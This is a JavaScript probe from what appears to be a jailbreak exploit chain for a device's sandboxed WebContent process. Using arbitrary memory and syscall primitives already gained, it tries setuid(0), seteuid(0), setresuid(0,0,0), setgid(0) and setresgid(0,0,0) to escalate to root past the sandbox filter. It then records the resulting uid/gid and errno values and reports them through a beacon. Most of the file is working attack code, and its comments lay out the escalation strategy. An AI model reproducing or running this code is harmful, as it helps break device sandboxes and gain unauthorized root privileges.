// probe551 — credential / saved-uid oracle (NOT a memory-corruption probe).
//
// Why this exists
// ---------------
// Phase 1 deliberately skipped the whole uid/gid syscall family ("do not probe
// setuid/setgid"). The independent 14.23 scene research (HandsomeHeise,
// lab/docs/findings.md) found the sibling picture is *inconsistent* there:
// setuid returns EPERM, but setgid/setresuid/getresuid/__setugid "panic" rather
// than being cleanly denied. That is a policy-coverage gap, not a model of the
// 14.00 filter. This probe settles 14.00 in one boot.
//
// The only way this yields a jailbreak without a kernel bug:
//   - getresuid reports the *saved* uid; if the WebContent process was spawned
//     by a privileged parent and dropped with seteuid(1) rather than setuid(1),
//     suid == 0 and seteuid(0) is legal POSIX;
//   - or the per-number sandbox filter simply does not cover setuid/seteuid/
//     setresuid, so the kernel's own rule (new euid == ruid || suid) applies.
//
// Rounds (index.html is authoritative for POC_ROUNDS):
//   0  snapshot only (control)
//   1  setuid(0)
//   2  seteuid(0)
//   3  setresuid(0,0,0)
//   4  setgid(0)        <- last-ish: the 14.23 research says setgid panics
//   5  setresgid(0,0,0)
//
// A panic in round 4/5 loses only that round; rounds 0-3 have already beaconed.
const P551_SYS = {
  getuid: 0x18,
  geteuid: 0x19,
  setuid: 0x17,
  getresuid: 0x168,
  getresgid: 0x169,
  seteuid: 0xb7,
  setegid: 0xb6,
  setresuid: 0x137,
  setresgid: 0x138,
  setgid: 0xb5,
};

let p551_buf = 0;

function p551_seed() {
  for (let i = 0; i < 0x20; i++) write8(p551_buf + i, 0xcc);
}

function poc_prepare() {
  p551_buf = malloc(0x20);
  p551_seed();
  // boot.js reads POC_ROUNDS before poc_prepare(); index.html is authoritative.
  // Kept here so the probe is self-describing if the harness is fixed later.
  globalThis.POC_ROUNDS = 6;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });

  const snapshot = () => [
    S(P551_SYS.getuid, [], 'uid'),
    S(P551_SYS.geteuid, [], 'euid'),
    S(P551_SYS.getresuid, [p551_buf, p551_buf + 4, p551_buf + 8], 'resuid'),
    S(P551_SYS.getresgid, [p551_buf + 12, p551_buf + 16, p551_buf + 20], 'resgid'),
    ER,
  ];

  if (R === 0) return snapshot();

  if (R === 1) {
    p551_seed();
    return [S(P551_SYS.setuid, [0], 'setuid0'), ER, ...snapshot()];
  }
  if (R === 2) {
    p551_seed();
    return [S(P551_SYS.seteuid, [0], 'seteuid0'), ER, ...snapshot()];
  }
  if (R === 3) {
    p551_seed();
    return [S(P551_SYS.setresuid, [0, 0, 0], 'setresuid000'), ER, ...snapshot()];
  }
  if (R === 4) {
    p551_seed();
    return [S(P551_SYS.setgid, [0], 'setgid0'), ER, ...snapshot()];
  }
  if (R === 5) {
    p551_seed();
    return [S(P551_SYS.setresgid, [0, 0, 0], 'setresgid000'), ER, ...snapshot()];
  }
  return [ER];
}

function p551_u32(off) {
  try {
    return read_uint32(read_memory(p551_buf + off, 4, 'p551'), 0);
  } catch (e) {
    return -1;
  }
}

function p551_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}

function p551_errno(x) {
  // errno_fn returns a pointer into the stage/errno page; read the u32 value.
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p551e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  // The last call is the errno marker; the two before it are the uid reads.
  const ids = `ru=${p551_u32(0)}|eu=${p551_u32(4)}|su=${p551_u32(8)}|rg=${p551_u32(12)}|eg=${p551_u32(16)}|sg=${p551_u32(20)}`;
  const ret = `getuid=${p551_num(v[v.length - 5])}|geteuid=${p551_num(v[v.length - 4])}`;
  const set = R === 0 ? '-' : p551_num(v[1]);
  beacon(
    'P551',
    `R=${R}|${ids}|${ret}|set=${set}|errno=${p551_errno(v[v.length - 1])}|n=${v.length}`,
  );
  return false;
}

function poc_finish() {}
